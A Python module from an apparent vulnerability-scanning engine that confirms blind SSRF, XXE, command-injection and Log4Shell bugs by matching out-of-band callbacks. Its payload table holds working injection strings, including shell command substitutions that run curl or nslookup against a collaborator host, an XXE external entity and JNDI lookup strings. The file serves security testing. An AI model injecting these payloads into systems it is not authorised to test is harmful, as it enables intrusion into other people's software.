# engine/verify/oob.py
"""Blind-bug verifier (SSRF / XXE / RCE / Log4Shell) — OOB callback oracle.

Blind vulnerabilities have no in-band tell, so the only trustworthy oracle is an
out-of-band interaction: the target must reach a unique collaborator host we
planted in the payload. `payloads_for(domain, vuln_class)` builds marker-embedded
payloads (the hunt skill injects them, then polls `engine/oast.py`); `verify()`
correlates recorded interactions back to those markers and confirms ONLY when a
matching callback was received. "We injected and nothing called back" is never a
confirmation. Fully deterministic and offline-testable: correlation is pure.
"""
from __future__ import annotations

import os
import sys

_HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, _HERE)
sys.path.insert(0, os.path.dirname(_HERE))
import base  # noqa: E402

_CLASS_MAP = {
    "ssrf": "ssrf", "server-side request forgery": "ssrf",
    "xxe": "xxe", "xml external entity": "xxe",
    "rce": "rce", "command injection": "rce", "os command injection": "rce",
    "log4shell": "log4shell", "log4j": "log4shell",
}


def payloads_for(domain, vuln_class):
    """Marker-embedded payloads for one blind class. `domain` is the unique OAST
    host (from oast.Oast.new_url); it IS the marker to correlate on later."""
    cls = _CLASS_MAP.get(str(vuln_class).lower(), str(vuln_class).lower())
    d = domain
    table = {
        "ssrf": ["http://%s/" % d, "https://%s/" % d, "//%s/" % d],
        "xxe": ['<!DOCTYPE r [<!ENTITY x SYSTEM "http://%s/e">]><r>&x;</r>' % d],
        "rce": ["; curl http://%s/ ;" % d, "$(curl http://%s/)" % d,
                "`curl http://%s/`" % d, "| nslookup %s" % d],
        "log4shell": ["${jndi:ldap://%s/a}" % d, "${jndi:dns://%s/a}" % d],
    }
    return [{"marker": d, "vector": cls, "payload": p}
            for p in table.get(cls, ["http://%s/" % d])]


def _interaction_text(it):
    if isinstance(it, str):
        return it
    if isinstance(it, dict):
        return " ".join(str(it.get(k, "")) for k in
                        ("full-id", "unique-id", "host", "raw", "remote-address"))
    return str(it)


def correlate(payloads, interactions):
    """Return the first marker that appears in any interaction, else None."""
    markers = []
    for p in payloads or []:
        markers.append(p["marker"] if isinstance(p, dict) else str(p))
    blobs = [_interaction_text(it).lower() for it in (interactions or [])]
    for m in markers:
        ml = str(m).lower()
        if any(ml in b for b in blobs):
            return m
    return None


def verify(finding, scope=None, **opts):
    raw = str(finding.get("vuln_class") or finding.get("vuln_type") or "ssrf")
    cls = _CLASS_MAP.get(raw.lower(), "ssrf")
    payloads = finding.get("oob_payloads")
    interactions = finding.get("oob_interactions")

    if not payloads:
        return base.skipped(cls, "no oob_payloads recorded (inject payloads_for() first)")
    if not interactions:
        return base.skipped(cls, "no oob_interactions recorded — no callback means no confirmation")

    hit = correlate(payloads, interactions)
    if hit:
        return base.confirmed(cls, "out-of-band callback received for planted marker",
                              "collaborator interaction on %s" % hit, marker=hit)
    return base.rejected(cls, "payloads planted but no matching OOB callback")


def _selftest():
    pl = payloads_for("abc123.oast.live", "ssrf")
    assert pl and all("abc123.oast.live" in p["payload"] for p in pl)
    assert payloads_for("x.oast", "log4shell")[0]["payload"].startswith("${jndi:")
    # correlation: a matching interaction confirms; a non-matching one does not
    inter = [{"full-id": "abc123.oast.live", "remote-address": "1.2.3.4"}]
    assert correlate(pl, inter) == "abc123.oast.live"
    assert correlate(pl, [{"full-id": "other.oast.live"}]) is None
    assert correlate(pl, []) is None
    # verify guards
    assert verify({"vuln_class": "ssrf"}).status == base.SKIPPED
    assert verify({"vuln_class": "ssrf", "oob_payloads": pl}).status == base.SKIPPED
    assert verify({"vuln_class": "ssrf", "oob_payloads": pl,
                   "oob_interactions": inter}).status == base.CONFIRMED
    assert verify({"vuln_class": "rce", "oob_payloads": payloads_for("z.oast", "rce"),
                   "oob_interactions": [{"host": "nope"}]}).status == base.REJECTED
    print("oob.py self-test: PASS")


if __name__ == "__main__":
    _selftest()
